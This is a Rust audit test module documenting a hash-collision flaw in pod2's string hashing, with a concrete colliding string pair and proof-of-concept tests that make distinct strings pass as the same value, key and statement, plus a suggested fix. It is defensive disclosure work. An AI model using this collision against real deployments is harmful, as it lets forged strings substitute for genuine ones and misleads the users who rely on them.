//! # hash-1 (Low): two different strings of 104 bytes or more can have the same raw value
//!
//! Found on 2026-12-10, after the fourth pass, while designing domain-tagged hashing (the fix
//! for table-1, arith-2 and ec-2). Checked on this branch (`e045f2ec`); DO's pin `331a1145` has
//! the same `hash_str` and `hash_fields`.
//!
//! ## Where
//!
//! - `hash_str` (`src/middleware/basetypes.rs` ~L288) appends a `0x01` byte to the string,
//!   packs it 7 bytes per field element (little-endian) and calls `hash_fields`.
//! - `hash_fields` (`basetypes.rs` ~L216) is plonky2's `PoseidonHash::hash_no_pad`: a sponge
//!   with rate 8 and capacity 4, all-zero initial state, **overwrite mode**, no padding, and
//!   the input length isn't absorbed. Each block of up to 8 elements overwrites the first
//!   elements of the state, then the state is permuted.
//!
//! When the last block has `m < 8` elements, positions `m..8` of the state keep what the
//! previous permutation left there. So for any input `x` with at least one full block before
//! a partial last block, `H(x) == H(x ‖ s)`, where `s` is those leftover state elements, which
//! anyone can compute from `x`. (With a single block the leftovers are zeros: that is the
//! `H([1]) == H([1, 0, …])` of table-1.)
//!
//! ## Building a collision
//!
//! Take a 104-byte string `A`. With the terminator it is 105 bytes, 15 elements: one full
//! block of 8, then a last block of 7. Its 15th element is a full 7-byte chunk: the last 6
//! bytes of `A` and the `0x01`. Let `r` be element 7 of the rate after the first block's
//! permutation; it depends only on the first 56 bytes of `A`. Hashing `A` absorbs
//! `[e_8..e_14, r]` as the second block.
//!
//! If `r` is itself a valid last chunk, then `B = A ‖ 0x01 ‖ bytes(r)[0..6]` (111 bytes, 16
//! elements) absorbs exactly the same second block, so `hash_str(A) == hash_str(B)`. A last
//! chunk with 6 content bytes has byte 6 equal to `0x01` and byte 7 zero (probability
//! `2^-16` for a random `r`), and `B` must be UTF-8 (all six bytes ASCII: `2^-6`). Grinding
//! the first 56 bytes of `A` finds one in about `2^22` Poseidon permutations: the pair below
//! took 2,703,321 tries, a few seconds in release. Longer strings work the same way.
//!
//! ## Impact
//!
//! Statements, Merkle keys and Merkle values only carry raw values, so the two strings are
//! interchangeable everywhere pod2 checks anything:
//!
//! - `Value::from(A) == Value::from(B)`, and every statement about one has the same hash as
//!   the same statement about the other. A pod proving `Equal(d["name"], A)` also verifies
//!   when its serialized statement says `B`.
//! - `StrKey::from(A) == StrKey::from(B)`: a dictionary with key `A` opens, and proves
//!   `Contains`, for key `B`, and a dictionary can't hold both.
//!
//! The attacker has to choose both strings (a generic second preimage of a given string isn't
//! possible this way), and `B` ends in an odd suffix (`\u{1}` and six bytes). That limits it
//! to settings where one party picks a long string that another party later compares by raw
//! value, for example a registered name or a content field checked against what is displayed.
//! No invariant of `pod2.md` mentions strings, but "no hash collisions" is an assumption the
//! invariants rely on, and this is a collision without breaking Poseidon.
//!
//! **Digital Objects:** DO's verification is not affected: it rebuilds `TxFinalized` from raw
//! values, and its own key names (`type`, `key`, the tx-dict keys) are short constants. An
//! application on DO that stores a user-chosen string of 104 bytes or more and later maps the
//! raw value back to text can be shown either string. I did not survey DO applications.
//!
//! ## Suggested fix
//!
//! Absorb the length: hash strings with the domain and the byte length in the sponge capacity
//! (`[String, len, 0, 0]`, as `hash_with_flag` does for Merkle nodes with a flag), which also
//! gives the domain separation that table-1, arith-2 and ec-2 need. This changes the raw value
//! of every string and string key. To keep existing data, strings of at most 55 bytes (one
//! block, which can't be extended: the terminator makes the last element nonzero) can keep the
//! current encoding, with only longer strings moving to the tagged one. Strings are never
//! hashed in the circuit, so neither option changes the circuit.
//!
//! The other variable-length uses of `hash_fields` / `hash_values` (applications calling them
//! directly, such as the nullifier in `src/examples`) have the same property; pod2's own
//! fixed-length uses (predicates, statements, `Hash(a, b)`, keys, verifier data) don't.
//!
//! ```text
//! cargo test --release --features mock --lib audit4::hash_01 -- --test-threads=2
//! ```

use std::collections::HashMap;

use plonky2::{
    field::types::{Field, PrimeField64},
    hash::{hashing::PlonkyPermutation, poseidon::PoseidonPermutation},
};

use crate::middleware::{containers::Dictionary, hash_str, Statement, StrKey, Value, ValueRef, F};

/// The colliding pair found by grinding the first 12 bytes of `A` (see the module docs).
fn pair() -> (String, String) {
    let a = format!("7pvlaaaaaaaa{}", "x".repeat(92));
    let b = format!("{a}\u{1}PA!xp\u{17}");
    (a, b)
}

/// `hash_str`'s packing: 7 bytes per element, little-endian.
fn pack(bytes: &[u8]) -> F {
    F::from_canonical_u64(bytes.iter().rev().fold(0, |v, b| (v << 8) | *b as u64))
}

/// PoC: `B`'s extra bytes are exactly the state element that hashing `A` leaves in its last
/// block, so the two strings hash the same.
#[test]
#[should_panic(expected = "two different strings hash the same")]
fn poc_long_strings_collide() {
    let (a, b) = pair();
    assert_eq!((a.len(), b.len()), (104, 111));
    assert_ne!(a, b);

    // State after absorbing the first 56 bytes of `A`: rate element 7 is what `A`'s second
    // (7-element) block leaves in place.
    let first_block = a.as_bytes()[..56].chunks(7).map(pack).collect::<Vec<_>>();
    let mut perm = PoseidonPermutation::<F>::new(std::iter::repeat(F::ZERO));
    perm.set_from_slice(&first_block, 0);
    perm.permute();
    let leftover = perm.as_ref()[7];
    // `B`'s 16th element (its 6 last bytes and the terminator) is that leftover element.
    let mut b_last = b.as_bytes()[105..].to_vec();
    b_last.push(1);
    assert_eq!(pack(&b_last), leftover);
    assert_eq!(leftover.to_canonical_u64() >> 48, 1);

    assert_eq!(
        hash_str(&a),
        hash_str(&b),
        "two different strings hash the same"
    );
}

/// PoC: the strings are the same value, the same key and the same statement argument.
#[test]
#[should_panic(expected = "assertion `left == right` failed")]
fn poc_colliding_strings_are_interchangeable() {
    let (a, b) = pair();
    let (va, vb) = (Value::from(a.as_str()), Value::from(b.as_str()));
    assert_eq!(va.raw(), vb.raw());
    assert_eq!(va, vb);
    assert_eq!(StrKey::from(a.as_str()), StrKey::from(b.as_str()));

    // A statement about `A` is a statement about `B`.
    let st_a = Statement::Equal(ValueRef::Literal(va.clone()), ValueRef::Literal(va.clone()));
    let st_b = Statement::Equal(ValueRef::Literal(vb.clone()), ValueRef::Literal(va));
    assert_eq!(st_a.hash(), st_b.hash());

    // A dictionary with key `A` answers and proves for key `B`, and can't hold both.
    let dict = Dictionary::new(HashMap::from([(StrKey::from(a.as_str()), Value::from(1))]));
    assert_eq!(
        dict.get(&StrKey::from(b.as_str())).unwrap(),
        Some(Value::from(1))
    );
    let (v, proof) = dict.prove(&StrKey::from(b.as_str())).unwrap();
    Dictionary::verify(dict.commitment(), &proof, &StrKey::from(b.as_str()), &v).unwrap();
    let both = Dictionary::new(HashMap::from([
        (StrKey::from(a.as_str()), Value::from(1)),
        (StrKey::from(b.as_str()), Value::from(2)),
    ]));
    assert_eq!(both.iter().count(), 1, "one entry for two different keys");
}
